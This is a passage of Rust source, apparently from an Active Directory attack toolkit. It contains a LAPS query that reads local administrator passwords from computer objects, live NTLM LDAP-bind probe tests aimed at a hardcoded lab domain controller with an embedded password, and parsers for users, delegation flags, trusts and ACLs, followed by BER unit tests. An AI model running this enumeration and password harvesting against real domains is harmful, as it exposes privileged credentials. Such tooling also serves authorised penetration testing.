                "(&(objectClass=computer)(sAMAccountName={}$))",
                name.trim_end_matches('$')
            ),
            None => "(objectClass=computer)".to_string(),
        };

        let attrs = &[
            "sAMAccountName",
            "dNSHostName",
            "ms-Mcs-AdmPwd",
            "ms-Mcs-AdmPwdExpirationTime",
            "msLAPS-Password",
        ];

        let entries = self
            .search_entries(&self.base_dn.clone(), &filter, attrs)
            .await?;
        let mut results = Vec::new();

        for entry in &entries {
            let computer_name = get_first_attr(entry, "sAMAccountName").unwrap_or_default();
            let dns_name = get_first_attr(entry, "dNSHostName").unwrap_or_default();

            // LAPS v1
            let laps_v1 = get_first_attr(entry, "ms-Mcs-AdmPwd");
            let laps_v1_expiry = get_first_attr(entry, "ms-Mcs-AdmPwdExpirationTime");

            // Windows LAPS / LAPS v2
            let laps_v2 = get_first_attr(entry, "msLAPS-Password");

            if laps_v1.is_some() || laps_v2.is_some() {
                results.push(LapsResult {
                    computer_name,
                    dns_name,
                    password: laps_v1.clone(),
                    expiration: laps_v1_expiry,
                    laps_v2_password: laps_v2,
                });
            }
        }

        info!("LAPS: {} computers with readable passwords", results.len());
        Ok(results)
    }
}

#[cfg(test)]
mod live_probe {
    //! Live diagnostics for the NTLM SASL handshake.
    //!
    //! These probe *what a real DC accepts* rather than asserting a fixed
    //! expectation, which is how the flag set and payload layout below were
    //! validated against Windows Server 2019/2022/2025:
    //!
    //! ```text
    //! OT_DC_HOST=192.168.5.200 cargo test -p overthrone-core --lib \
    //!   proto::ldap::live_probe -- --ignored --nocapture
    //! ```
    use super::*;
    use crate::proto::ntlm;
    use crate::proto::smb2;

    fn host() -> String {
        std::env::var("OT_DC_HOST").unwrap_or_else(|_| "192.168.5.200".into())
    }

    /// Send a bare GSS-SPNEGO NEGOTIATE and report what the DC answers.
    /// A DC that likes the token replies rc=14 (saslBindInProgress).
    async fn probe(label: &str, type1: Vec<u8>, domain: &str) {
        let addr = format!("{}:{LDAP_PORT}", host());
        let Ok(mut stream) = tokio::net::TcpStream::connect(&addr).await else {
            println!("[{label}] SKIP: cannot connect to {addr}");
            return;
        };
        // MS-NLMP 2.2.1.1: NegotiateFlags immediately follow MessageType.
        let flags = u32::from_le_bytes([type1[12], type1[13], type1[14], type1[15]]);
        let spnego = smb2::wrap_spnego_init(&type1);
        let bind = build_bind_sasl(&mut [], 1, "GSS-SPNEGO", &spnego);
        if raw_ldap_send(&mut stream, &bind).await.is_err() {
            println!("[{label}] send failed");
            return;
        }
        match raw_ldap_recv(&mut stream).await {
            Ok(resp) => {
                let (rc, _dn, diag) = parse_bind_response_result(&resp);
                println!(
                    "[{label}] type1={} bytes flags=0x{flags:08x} domain='{domain}' -> rc={rc} {diag}",
                    type1.len()
                );
            }
            Err(e) => println!("[{label}] recv failed: {e}"),
        }
    }

    /// Drive the full 3-step GSS-SPNEGO handshake with variations of the final
    /// AUTHENTICATE token, reporting the rc the DC answers with. Isolates which
    /// part of the token the DC objects to.
    async fn probe_full_handshake(label: &str, include_version: bool, mech_mic: bool) {
        use crate::proto::ntlm::{self, NtlmAuthConfig};
        let addr = format!("{}:{LDAP_PORT}", host());
        let Ok(mut stream) = tokio::net::TcpStream::connect(&addr).await else {
            println!("[{label}] SKIP: cannot connect to {addr}");
            return;
        };
        let domain = "LAINOSCP";
        let nt_hash = ntlm::nt_hash("GoldSeagull123");

        let negotiate = ntlm::build_negotiate_message_ex(domain, include_version);
        let spnego_init = smb2::wrap_spnego_init(&negotiate);
        let req1 = build_bind_sasl(&mut [], 1, "GSS-SPNEGO", &spnego_init);
        if raw_ldap_send(&mut stream, &req1).await.is_err() {
            println!("[{label}] send(type1) failed");
            return;
        }
        let Ok(resp1) = raw_ldap_recv(&mut stream).await else {
            println!("[{label}] recv(type1) failed");
            return;
        };
        let (rc1, _, diag1) = parse_bind_response_result(&resp1);
        if rc1 != 14 {
            println!("[{label}] negotiate rc={rc1} {diag1}");
            return;
        }
        println!(
            "[{label}] challenge bindResponse: {:02x?}",
            &resp1[..resp1.len().min(96)]
        );
        let Ok(creds) = parse_bind_response_sasl(&resp1) else {
            println!("[{label}] no SASL creds in response");
            return;
        };
        println!(
            "[{label}] challenge sasl creds: {:02x?}",
            &creds[..creds.len().min(48)]
        );
        let Ok(challenge_bytes) = smb2::extract_ntlmssp_from_spnego(&creds) else {
            println!("[{label}] no NTLMSSP token in challenge");
            return;
        };
        let Ok(challenge) = ntlm::parse_challenge_message(&challenge_bytes) else {
            println!("[{label}] challenge parse failed");
            return;
        };
        let effective_domain = challenge
            .target_info
            .as_deref()
            .and_then(extract_nb_domain_from_target_info)
            .unwrap_or_else(|| domain.to_uppercase());

        let auth = ntlm::build_authenticate_message_full(
            &effective_domain,
            "shannon",
            &nt_hash,
            &challenge.challenge,
            challenge.target_info.as_deref(),
            ntlm::NTLMSSP_CLIENT_FLAGS,
            challenge.flags,
            &NtlmAuthConfig {
                service: Some("ldap"),
                negotiate_message: Some(&negotiate),
                challenge_message: Some(&challenge_bytes),
                include_version,
                key_exchange: true,
                client_challenge: None,
            },
        );
        println!(
            "[{label}] type3={} bytes mic={:?}",
            auth.message.len(),
            auth.mic.as_ref().map(|m| m.len())
        );
        println!("[{label}] type3 hdr: {:02x?}", &auth.message[..96]);
        let spnego_resp = if mech_mic {
            let mut signer = ntlm::NtlmSigner::new(auth.flags, &auth.exported_session_key);
            let mic = signer.sign_mech_list_mic(smb2::SPNEGO_NTLMSSP_MECHLIST);
            smb2::wrap_spnego_response_with_mic(&auth.message, &mic)
        } else {
            smb2::wrap_spnego_response(&auth.message)
        };
        println!(
            "[{label}] spnego req2: {:02x?}",
            &spnego_resp[..spnego_resp.len().min(32)]
        );
        let req2 = build_bind_sasl(&mut [], 2, "GSS-SPNEGO", &spnego_resp);
        if raw_ldap_send(&mut stream, &req2).await.is_err() {
            println!("[{label}] send(type3) failed");
            return;
        }
        match raw_ldap_recv(&mut stream).await {
            Ok(resp) => {
                let (rc, _, diag) = parse_bind_response_result(&resp);
                println!("[{label}] authenticate rc={rc} {diag}");
            }
            Err(e) => println!("[{label}] recv(type3) failed: {e}"),
        }
    }

    #[tokio::test]
    #[ignore = "requires live DC"]
    async fn probe_full_handshake_variants() {
        probe_full_handshake("version+mic+mechListMIC", true, true).await;
        probe_full_handshake("version+mic, no mechListMIC", true, false).await;
        probe_full_handshake("no version, no MIC", false, false).await;
    }

    #[tokio::test]
    #[ignore = "requires live DC"]
    async fn probe_ntlm_negotiate_variants() {
        let variants: Vec<(&str, u32, &str)> = vec![
            ("client-flags + version + domain", 0, "LAINOSCP"),
            ("client-flags + version, no domain", 1, ""),
            ("client-flags, no version, no domain", 2, ""),
            ("client-flags, no version, domain", 3, "LAINOSCP"),
            ("no key-exch", 4, ""),
        ];
        for (label, kind, domain) in variants {
            let base = ntlm::NTLMSSP_CLIENT_FLAGS | ntlm::NTLMSSP_NEGOTIATE_VERSION;
            let flags = match kind {
                0 => base,
                1 => base,
                2 => ntlm::NTLMSSP_CLIENT_FLAGS,
                3 => ntlm::NTLMSSP_CLIENT_FLAGS,
                _ => {
                    ntlm::NTLMSSP_CLIENT_FLAGS
                        | ntlm::NTLMSSP_NEGOTIATE_VERSION & !ntlm::NTLMSSP_NEGOTIATE_KEY_EXCH
                }
            };
            let type1 = ntlm::build_negotiate_message_with_flags(domain, flags);
            probe(label, type1, domain).await;
        }
    }
}

#[cfg(test)]
impl LdapSession {
    /// Build an unbound LDAP session for unit tests that need a `LdapSession`
    /// value but do not perform actual network I/O.
    pub fn test_unbound(dc_ip: &str, domain: &str, base_dn: &str) -> Self {
        Self {
            ldap: None,
            raw: None,
            base_dn: base_dn.to_string(),
            domain: domain.to_string(),
            dc_ip: dc_ip.to_string(),
            bind_type: BindType::Authenticated,
        }
    }
}

/// LAPS password query result
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct LapsResult {
    /// Object or account name.
    pub computer_name: String,
    /// Object or account name.
    pub dns_name: String,
    /// LAPS v1 password (ms-Mcs-AdmPwd)
    pub password: Option<String>,
    /// LAPS v1 expiration time
    pub expiration: Option<String>,
    /// Windows LAPS / LAPS v2 password (JSON blob)
    pub laps_v2_password: Option<String>,
}

// ===========================================================
//  Parsing Helpers
// ===========================================================

/// Convert "corp.local" to "DC=corp,DC=local"
fn domain_to_base_dn(domain: &str) -> String {
    domain
        .split('.')
        .map(|part| format!("DC={part}"))
        .collect::<Vec<_>>()
        .join(",")
}

/// Get the first value of a named attribute from a SearchEntry
fn get_first_attr(entry: &SearchEntry, attr: &str) -> Option<String> {
    entry.attrs.get(attr).and_then(|vals| vals.first()).cloned()
}

/// Get all values of a named attribute from a SearchEntry
fn get_attr_values(entry: &SearchEntry, attr: &str) -> Vec<String> {
    entry.attrs.get(attr).cloned().unwrap_or_default()
}

/// Case-insensitive first-value attribute lookup on a SearchEntry.
pub fn search_entry_attr(entry: &SearchEntry, attr: &str) -> Option<String> {
    if let Some(v) = entry.attrs.get(attr).and_then(|vals| vals.first()) {
        return Some(v.clone());
    }
    for (key, vals) in &entry.attrs {
        if key.eq_ignore_ascii_case(attr)
            && let Some(v) = vals.first()
        {
            return Some(v.clone());
        }
    }
    None
}

/// Derive the original DN of a tombstone from its `\\0ADEL:` DN and the
/// `lastKnownParent` attribute.
pub fn original_dn_from_tombstone(deleted_dn: &str, last_known_parent: &str) -> Option<String> {
    let (cn_part, _) = deleted_dn.split_once("\0ADEL:")?;
    let parent = last_known_parent.trim();
    if parent.is_empty() {
        return None;
    }
    Some(format!(
        "{},{}",
        cn_part.trim_end_matches(','),
        parent.trim_start_matches(',')
    ))
}

/// Extract the object GUID from a tombstone `name` attribute (`<cn>:<guid>`).
pub fn tombstone_guid(name: &str) -> Option<&str> {
    name.rsplit_once(':')
        .map(|(_, guid)| guid.trim())
        .filter(|g| !g.is_empty())
}

/// Parse a numeric attribute, returning 0 if absent or unparseable
fn get_attr_u32(entry: &SearchEntry, attr: &str) -> u32 {
    get_first_attr(entry, attr)
        .and_then(|v| v.parse::<u32>().ok())
        .unwrap_or(0)
}

/// Parse a numeric attribute as i32
fn get_attr_i32(entry: &SearchEntry, attr: &str) -> i32 {
    get_first_attr(entry, attr)
        .and_then(|v| v.parse::<i32>().ok())
        .unwrap_or(0)
}

/// Parse a SearchEntry into an AdUser
fn parse_ad_user(entry: &SearchEntry) -> AdUser {
    let uac = get_attr_u32(entry, "userAccountControl");
    AdUser {
        sam_account_name: get_first_attr(entry, "sAMAccountName").unwrap_or_default(),
        distinguished_name: entry.dn.clone(),
        user_principal_name: get_first_attr(entry, "userPrincipalName"),
        user_account_control: uac,
        member_of: get_attr_values(entry, "memberOf"),
        service_principal_names: get_attr_values(entry, "servicePrincipalName"),
        admin_count: get_first_attr(entry, "adminCount")
            .map(|v| v == "1")
            .unwrap_or(false),
        pwd_last_set: get_first_attr(entry, "pwdLastSet"),
        last_logon: get_first_attr(entry, "lastLogonTimestamp"),
        description: get_first_attr(entry, "description"),
        allowed_to_delegate_to: get_attr_values(entry, "msDS-AllowedToDelegateTo"),
        enabled: (uac & UAC_ACCOUNT_DISABLE) == 0,
        dont_req_preauth: (uac & UAC_DONT_REQ_PREAUTH) != 0,
        trusted_for_delegation: (uac & UAC_TRUSTED_FOR_DELEGATION) != 0,
        constrained_delegation: (uac & UAC_TRUSTED_TO_AUTH_FOR_DELEGATION) != 0,
    }
}

/// Parse a SearchEntry into an AdComputer
fn parse_ad_computer(entry: &SearchEntry) -> AdComputer {
    let uac = get_attr_u32(entry, "userAccountControl");
    AdComputer {
        sam_account_name: get_first_attr(entry, "sAMAccountName").unwrap_or_default(),
        distinguished_name: entry.dn.clone(),
        dns_hostname: get_first_attr(entry, "dNSHostName"),
        operating_system: get_first_attr(entry, "operatingSystem"),
        os_version: get_first_attr(entry, "operatingSystemVersion"),
        user_account_control: uac,
        service_principal_names: get_attr_values(entry, "servicePrincipalName"),
        allowed_to_delegate_to: get_attr_values(entry, "msDS-AllowedToDelegateTo"),
        last_logon: get_first_attr(entry, "lastLogonTimestamp"),
        unconstrained_delegation: (uac & UAC_TRUSTED_FOR_DELEGATION) != 0,
        constrained_delegation: (uac & UAC_TRUSTED_TO_AUTH_FOR_DELEGATION) != 0,
    }
}

/// Parse a SearchEntry into an AdGroup
fn parse_ad_group(entry: &SearchEntry) -> AdGroup {
    AdGroup {
        sam_account_name: get_first_attr(entry, "sAMAccountName").unwrap_or_default(),
        distinguished_name: entry.dn.clone(),
        members: get_attr_values(entry, "member"),
        member_of: get_attr_values(entry, "memberOf"),
        description: get_first_attr(entry, "description"),
        admin_count: get_first_attr(entry, "adminCount")
            .map(|v| v == "1")
            .unwrap_or(false),
        group_type: get_attr_i32(entry, "groupType"),
    }
}

/// Parse a SearchEntry into an AdTrust
fn parse_ad_trust(entry: &SearchEntry) -> AdTrust {
    AdTrust {
        trust_partner: get_first_attr(entry, "trustPartner").unwrap_or_default(),
        trust_direction: TrustDirection::from_raw(get_attr_u32(entry, "trustDirection")),
        trust_type: TrustType::from_raw(get_attr_u32(entry, "trustType")),
        trust_attributes: get_attr_u32(entry, "trustAttributes"),
        flat_name: get_first_attr(entry, "flatName"),
    }
}

/// Map common LDAP result codes to readable strings
fn ldap_rc_to_string(rc: u32) -> &'static str {
    match rc {
        0 => "Success",
        1 => "Operations error",
        2 => "Protocol error",
        3 => "Time limit exceeded",
        4 => "Size limit exceeded",
        7 => "Auth method not supported",
        8 => "Strong auth required",
        10 => "Referral",
        32 => "No such object",
        34 => "Invalid DN syntax",
        48 => "Inappropriate authentication",
        49 => "Invalid credentials",
        50 => "Insufficient access rights",
        51 => "Busy",
        52 => "Unavailable",
        53 => "Unwilling to perform",
        65 => "Object class violation",
        68 => "Entry already exists",
        _ => "Unknown error",
    }
}

// ===========================================================
//  Paged Results Control (RFC 2696) -- BER encoding/decoding
// ===========================================================

/// Build a BER-encoded Simple Paged Results Control for LDAP requests.
/// The control value is a BER `SEQUENCE { INTEGER size, OCTET STRING cookie }`.
fn build_paged_results_control(page_size: i32, cookie: &[u8]) -> RawControl {
    let mut inner = Vec::new();
    ber_write_integer(&mut inner, page_size as i64);
    ber_write_octet_string(&mut inner, cookie);

    let mut val = Vec::new();
    val.push(0x30); // SEQUENCE tag
    ber_write_length(&mut val, inner.len());
    val.extend(inner);

    RawControl {
        ctype: PAGED_RESULTS_OID.to_string(),
        crit: true,
        val: Some(val),
    }
}

/// Build SD_FLAGS control to specify which SD parts to return.
fn build_sd_flags_control(flags: u32) -> RawControl {
    // Value is a BER SEQUENCE { INTEGER flags }
    let mut inner = Vec::new();
    ber_write_integer(&mut inner, flags as i64);

    let mut val = Vec::new();
    val.push(0x30);
    ber_write_length(&mut val, inner.len());
    val.extend(inner);

    RawControl {
        ctype: SD_FLAGS_OID.to_string(),
        crit: true,
        val: Some(val),
    }
}

/// BER-encode an LDAP control for the raw backend.
/// Format: SEQUENCE { OCTET STRING (oid), [1] BOOLEAN (criticality), OCTET STRING (value) }
fn encode_control_ber(oid: &str, critical: bool, value: &[u8]) -> Vec<u8> {
    let mut seq = Vec::new();
    // OID
    seq.extend_from_slice(&ber_octet_string(oid.as_bytes()));
    // Criticality is a plain (Universal) BOOLEAN per RFC 4511 `Control`, the
    // same tag ldap3 emits (`controls_impl::build_tag`). A context tag such as
    // [1] here makes a Windows DC reject the whole search as a protocol error.
    if critical {
        seq.extend_from_slice(&ber_boolean(true));
    }
    // Value
    if !value.is_empty() {
        seq.extend_from_slice(&ber_octet_string(value));
    }
    ber_tlv(0x30, &seq) // SEQUENCE
}

/// Extract the paged results cookie from LDAP response controls.
/// Iterates through response controls looking for the Paged Results OID,
/// then parses the BER-encoded value to extract the cookie.
fn extract_paged_cookie(ctrls: &[ldap3::controls::Control]) -> Vec<u8> {
    for ctrl in ctrls {
        if let Control(Some(ControlType::PagedResults), raw) = ctrl {
            return raw.parse::<PagedResults>().cookie;
        }
    }
    Vec::new()
}

/// BER-encode an INTEGER value and append to buf
fn ber_write_integer(buf: &mut Vec<u8>, val: i64) {
    buf.push(0x02); // INTEGER tag

    let mut content = Vec::new();
    if val == 0 {
        content.push(0);
    } else if val > 0 {
        let mut v = val;
        while v > 0 {
            content.push((v & 0xFF) as u8);
            v >>= 8;
        }
        // Add leading zero if high bit is set (two's complement positive)
        if content.last().unwrap_or(&0) & 0x80 != 0 {
            content.push(0);
        }
        content.reverse();
    } else {
        // Negative (shouldn't occur for page sizes)
        content.push(0);
    }

    ber_write_length(buf, content.len());
    buf.extend(content);
}

/// BER-encode an OCTET STRING and append to buf
fn ber_write_octet_string(buf: &mut Vec<u8>, data: &[u8]) {
    buf.push(0x04); // OCTET STRING tag
    ber_write_length(buf, data.len());
    buf.extend(data);
}

/// BER-encode a length value and append to buf
fn ber_write_length(buf: &mut Vec<u8>, len: usize) {
    if len < 128 {
        buf.push(len as u8);
    } else if len < 256 {
        buf.push(0x81);
        buf.push(len as u8);
    } else {
        buf.push(0x82);
        buf.push((len >> 8) as u8);
        buf.push((len & 0xFF) as u8);
    }
}

// ===========================================================
//  NT Security Descriptor Parsing
// ===========================================================

/// Parse a binary NT Security Descriptor (SECURITY_DESCRIPTOR_RELATIVE format).
/// Returns `(owner_sid, Vec<AceEntry>)` containing the DACL entries.
pub fn parse_security_descriptor(
    data: &[u8],
) -> std::result::Result<(String, Vec<AceEntry>), String> {
    // SECURITY_DESCRIPTOR_RELATIVE layout:
    //   0: Revision (u8) -- must be 1
    //   1: Sbz1 (u8)
    //   2-3: Control (u16 LE) -- SE_DACL_PRESENT = 0x0004
    //   4-7: OffsetOwner (u32 LE)
    //   8-11: OffsetGroup (u32 LE)
    //  12-15: OffsetSacl (u32 LE)
    //  16-19: OffsetDacl (u32 LE)
    if data.len() < 20 {
        return Err(format!(
            "Security Descriptor too short: expected at least 20 bytes, got {}",
            data.len()
        ));
    }

    let _revision = data[0];
    let control = u16::from_le_bytes([data[2], data[3]]);
    let offset_owner = u32::from_le_bytes([data[4], data[5], data[6], data[7]]) as usize;
    let offset_dacl = u32::from_le_bytes([data[16], data[17], data[18], data[19]]) as usize;

    // Parse owner SID
    let owner_sid = if offset_owner > 0 && offset_owner < data.len() {
        parse_sid(&data[offset_owner..])
    } else {
        "S-1-0-0".to_string()
    };

    // Check SE_DACL_PRESENT
    if control & 0x0004 == 0 || offset_dacl == 0 || offset_dacl >= data.len() {
        return Ok((owner_sid, Vec::new()));
    }

    // Parse ACL header
    let acl = &data[offset_dacl..];
    if acl.len() < 8 {
        return Err(format!(
            "Security Descriptor ACL section too short: expected at least 8 bytes, got {}",
            acl.len()
        ));
    }

    let _acl_revision = acl[0];
    let _acl_size = u16::from_le_bytes([acl[2], acl[3]]);
    let ace_count = u16::from_le_bytes([acl[4], acl[5]]) as usize;

    let mut aces = Vec::new();
    let mut offset = 8; // Start after ACL header

    for _ in 0..ace_count {
        if offset + 4 > acl.len() {
            break;
        }

        let ace_type_raw = acl[offset];
        let ace_flags = acl[offset + 1];
        let ace_size = u16::from_le_bytes([acl[offset + 2], acl[offset + 3]]) as usize;

        if ace_size < 4 || offset + ace_size > acl.len() {
            break;
        }

        let ace_data = &acl[offset..offset + ace_size];
        let ace_type = AceType::from_raw(ace_type_raw);

        match ace_type_raw {
            // ACCESS_ALLOWED_ACE (0x00) / ACCESS_DENIED_ACE (0x01)
            0x00 | 0x01 if ace_data.len() >= 8 => {
                let mask = u32::from_le_bytes([ace_data[4], ace_data[5], ace_data[6], ace_data[7]]);
                let sid = if ace_data.len() > 8 {
                    parse_sid(&ace_data[8..])
                } else {
                    "S-1-0-0".to_string()
                };

                aces.push(AceEntry {
                    ace_type,
                    ace_flags,
                    access_mask: mask,
                    trustee_sid: sid,
                    object_type: None,
                    inherited_object_type: None,
                });
            }
            // ACCESS_ALLOWED_OBJECT_ACE (0x05) / ACCESS_DENIED_OBJECT_ACE (0x06)
            0x05 | 0x06 if ace_data.len() >= 12 => {
                let mask = u32::from_le_bytes([ace_data[4], ace_data[5], ace_data[6], ace_data[7]]);
                let obj_flags =
                    u32::from_le_bytes([ace_data[8], ace_data[9], ace_data[10], ace_data[11]]);

                let mut pos = 12;
                let object_type = if obj_flags & 0x01 != 0 && pos + 16 <= ace_data.len() {
                    let guid = format_guid(&ace_data[pos..pos + 16]);
                    pos += 16;
                    Some(guid)
                } else {
                    None
                };

                let inherited = if obj_flags & 0x02 != 0 && pos + 16 <= ace_data.len() {
                    let guid = format_guid(&ace_data[pos..pos + 16]);
                    pos += 16;
                    Some(guid)
                } else {
                    None
                };

                let sid = if pos < ace_data.len() {
                    parse_sid(&ace_data[pos..])
                } else {
                    "S-1-0-0".to_string()
                };

                aces.push(AceEntry {
                    ace_type,
                    ace_flags,
                    access_mask: mask,
                    trustee_sid: sid,
                    object_type,
                    inherited_object_type: inherited,
                });
            }
            _ => {
                // Skip unrecognized ACE types
            }
        }

        offset += ace_size;
    }

    Ok((owner_sid, aces))
}

/// Build a SID-to-SAM-account-name mapping for users and computers.
/// Used by ACL ingestion to resolve trustee SIDs to graph node names.
pub async fn build_sid_map(session: &mut LdapSession) -> HashMap<String, String> {
    let filter = "(|(objectClass=user)(objectClass=computer))";
    let attrs = &["sAMAccountName", "objectSid"];
    let base = session.base_dn.clone();
    let entries: Vec<SearchEntry> = match &mut session.raw {
        Some(raw) => raw.search(&base, filter, attrs).await.unwrap_or_default(),
        None => {
            let Some(ldap) = session.ldap.as_mut() else {
                return HashMap::new();
            };
            let (rs, _res) = match ldap.search(&base, Scope::Subtree, filter, attrs).await {
                Ok(sr) => match sr.success() {
                    Ok(pair) => pair,
                    Err(_) => return HashMap::new(),
                },
                Err(_) => return HashMap::new(),
            };
            rs.into_iter().map(SearchEntry::construct).collect()
        }
    };

    let mut map = HashMap::new();
    for entry in &entries {
        if let Some(name) = entry
            .attrs
            .get("sAMAccountName")
            .and_then(|v: &Vec<String>| v.first())
            && let Some(sid_bytes) = entry
                .bin_attrs
                .get("objectSid")
                .and_then(|v: &Vec<Vec<u8>>| v.first())
        {
            map.insert(parse_sid(sid_bytes), name.clone());
        }
    }
    map
}

/// Parse a SID from raw bytes to string format (S-1-5-21-...)
fn parse_sid(data: &[u8]) -> String {
    if data.len() < 8 {
        return "S-1-0-0".to_string();
    }
    let revision = data[0];
    let sub_count = data[1] as usize;
    let authority =
        u64::from_be_bytes([0, 0, data[2], data[3], data[4], data[5], data[6], data[7]]);
    let mut sid = format!("S-{revision}-{authority}");
    for i in 0..sub_count {
        let off = 8 + (i * 4);
        if off + 4 > data.len() {
            break;
        }
        let sub = u32::from_le_bytes([data[off], data[off + 1], data[off + 2], data[off + 3]]);
        sid.push_str(&format!("-{sub}"));
    }
    sid
}

/// Format a 16-byte GUID as a string (xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx).
/// Uses the mixed-endian format that Windows GUIDs use:
/// - bytes 0-3: little-endian u32
/// - bytes 4-5: little-endian u16
/// - bytes 6-7: little-endian u16
/// - bytes 8-15: big-endian (raw order)
fn format_guid(data: &[u8]) -> String {
    if data.len() < 16 {
        return "00000000-0000-0000-0000-000000000000".to_string();
    }
    let d1 = u32::from_le_bytes([data[0], data[1], data[2], data[3]]);
    let d2 = u16::from_le_bytes([data[4], data[5]]);
    let d3 = u16::from_le_bytes([data[6], data[7]]);
    format!(
        "{:08x}-{:04x}-{:04x}-{:02x}{:02x}-{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}",
        d1, d2, d3, data[8], data[9], data[10], data[11], data[12], data[13], data[14], data[15]
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    // -- BER primitives --

    #[test]
    fn test_ber_len_bytes_short() {
        assert_eq!(ber_len_bytes(0), vec![0]);
        assert_eq!(ber_len_bytes(1), vec![1]);
        assert_eq!(ber_len_bytes(127), vec![127]);
    }

    #[test]
    fn test_ber_len_bytes_long_1byte() {
        assert_eq!(ber_len_bytes(128), vec![0x81, 128]);
        assert_eq!(ber_len_bytes(255), vec![0x81, 255]);
    }

    #[test]
    fn test_ber_len_bytes_long_2byte() {
        assert_eq!(ber_len_bytes(256), vec![0x82, 1, 0]);
        assert_eq!(ber_len_bytes(65535), vec![0x82, 255, 255]);
    }

    #[test]
    fn test_ber_len_bytes_long_3byte() {
        assert_eq!(ber_len_bytes(65536), vec![0x83, 1, 0, 0]);
        assert_eq!(ber_len_bytes(0xFFFFFF), vec![0x83, 255, 255, 255]);
    }

    #[test]
    fn test_ber_tlv() {
        assert_eq!(
            ber_tlv(0x04, b"test"),
            vec![0x04, 0x04, b't', b'e', b's', b't']
        );
        assert_eq!(ber_tlv(0x30, &[]), vec![0x30, 0x00]);
    }

    #[test]
    fn test_ber_integer() {
        // tag=0x02 + length + value
        assert_eq!(ber_integer(0), vec![0x02, 0x01, 0x00]);
        assert_eq!(ber_integer(1), vec![0x02, 0x01, 0x01]);
        assert_eq!(ber_integer(127), vec![0x02, 0x01, 0x7F]);
        assert_eq!(ber_integer(128), vec![0x02, 0x02, 0x00, 0x80]);
        assert_eq!(ber_integer(256), vec![0x02, 0x02, 0x01, 0x00]);
        assert_eq!(ber_integer(65535), vec![0x02, 0x03, 0x00, 0xFF, 0xFF]);
        assert_eq!(ber_integer(0x7FFFFF), vec![0x02, 0x03, 0x7F, 0xFF, 0xFF]);
        assert_eq!(
            ber_integer(0x800000),
            vec![0x02, 0x04, 0x00, 0x80, 0x00, 0x00]
        );
        assert_eq!(
            ber_integer(0xFFFFFFFF),
            vec![0x02, 0x04, 0xFF, 0xFF, 0xFF, 0xFF]
        );
    }

    #[test]
    fn test_ber_octet_string() {
        assert_eq!(ber_octet_string(b""), vec![0x04, 0x00]);
        assert_eq!(ber_octet_string(b"hi"), vec![0x04, 0x02, b'h', b'i']);
    }

    #[test]
    fn test_ber_boolean() {
        assert_eq!(ber_boolean(true), vec![0x01, 0x01, 0xFF]);
        assert_eq!(ber_boolean(false), vec![0x01, 0x01, 0x00]);
    }

    #[test]
    fn test_ber_enumerated() {
        assert_eq!(ber_enumerated(0), vec![0x0A, 0x01, 0x00]);
        assert_eq!(ber_enumerated(2), vec![0x0A, 0x01, 0x02]);
        assert_eq!(ber_enumerated(80), vec![0x0A, 0x01, 0x50]);
    }

    #[test]
    fn test_ber_sequence() {
        assert_eq!(ber_sequence(&[]), vec![0x30, 0x00]);
        assert_eq!(ber_sequence(&[0x01, 0x02]), vec![0x30, 0x02, 0x01, 0x02]);
    }

    // -- BER writers --

    #[test]
    fn test_ber_write_length() {
        let mut buf = Vec::new();
        ber_write_length(&mut buf, 0);
        assert_eq!(buf, vec![0]);
        buf.clear();
        ber_write_length(&mut buf, 127);
        assert_eq!(buf, vec![127]);
        buf.clear();
        ber_write_length(&mut buf, 128);
        assert_eq!(buf, vec![0x81, 128]);
        buf.clear();
        ber_write_length(&mut buf, 255);
        assert_eq!(buf, vec![0x81, 255]);
        buf.clear();
        ber_write_length(&mut buf, 256);
        assert_eq!(buf, vec![0x82, 1, 0]);
        buf.clear();
        ber_write_length(&mut buf, 65535);
        assert_eq!(buf, vec![0x82, 255, 255]);
    }

    #[test]
    fn test_ber_write_integer() {
        let mut buf = Vec::new();
        ber_write_integer(&mut buf, 0);
        assert_eq!(buf, vec![0x02, 0x01, 0x00]);
        buf.clear();
        ber_write_integer(&mut buf, 1);
        assert_eq!(buf, vec![0x02, 0x01, 0x01]);
        buf.clear();
        ber_write_integer(&mut buf, 127);
        assert_eq!(buf, vec![0x02, 0x01, 0x7F]);
        buf.clear();
        ber_write_integer(&mut buf, 128);
        assert_eq!(buf, vec![0x02, 0x02, 0x00, 0x80]);
        buf.clear();
        // 65535 = 0xFFFF -> high bit set -> leading zero byte added
        ber_write_integer(&mut buf, 65535);
        assert_eq!(buf, vec![0x02, 0x03, 0x00, 0xFF, 0xFF]);
        buf.clear();
        ber_write_integer(&mut buf, 65536);
        assert_eq!(buf, vec![0x02, 0x03, 0x01, 0x00, 0x00]);
    }

    #[test]
    fn test_ber_write_octet_string() {
        let mut buf = Vec::new();
        ber_write_octet_string(&mut buf, b"");
        assert_eq!(buf, vec![0x04, 0x00]);
        buf.clear();
        ber_write_octet_string(&mut buf, b"abc");
        assert_eq!(buf, vec![0x04, 0x03, b'a', b'b', b'c']);
    }

    // -- BER reader --

    #[test]
    fn test_ber_read_tlv_integer() {
        let data = ber_integer(42);
        let mut off = 0usize;
        let result = ber_read_tlv(&data, &mut off);
        assert_eq!(result, Some((0x02, vec![42])));
        assert_eq!(off, data.len());
    }

    #[test]
    fn test_ber_read_tlv_sequence() {
        let inner = ber_integer(1);
        let data = ber_sequence(&inner);
        let mut off = 0usize;
        let result = ber_read_tlv(&data, &mut off);
        assert_eq!(result, Some((0x30, vec![0x02, 0x01, 0x01])));
        assert_eq!(off, data.len());
    }

    #[test]
    fn test_ber_read_tlv_long_length() {
        let data = vec![0x04, 0x82, 0x00, 0x04, b't', b'e', b's', b't'];
        let mut off = 0usize;
        let result = ber_read_tlv(&data, &mut off);
        assert_eq!(result, Some((0x04, b"test".to_vec())));
        assert_eq!(off, data.len());
    }

    #[test]
    fn test_ber_read_tlv_empty() {
        let mut off = 0usize;
        assert_eq!(ber_read_tlv(&[], &mut off), None);
        assert_eq!(off, 0);
    }

    #[test]
    fn test_ber_read_tlv_truncated_tag() {
        let mut off = 0usize;
        assert_eq!(ber_read_tlv(&[0x30], &mut off), None);
    }

    #[test]
    fn test_ber_read_tlv_truncated_data() {
        let mut off = 0usize;
        assert_eq!(ber_read_tlv(&[0x04, 0x05, b'h'], &mut off), None);
    }

    // -- domain_to_base_dn --

    #[test]
    fn test_domain_to_base_dn_single() {
        assert_eq!(domain_to_base_dn("corp"), "DC=corp");
    }

    #[test]
    fn test_domain_to_base_dn_standard() {
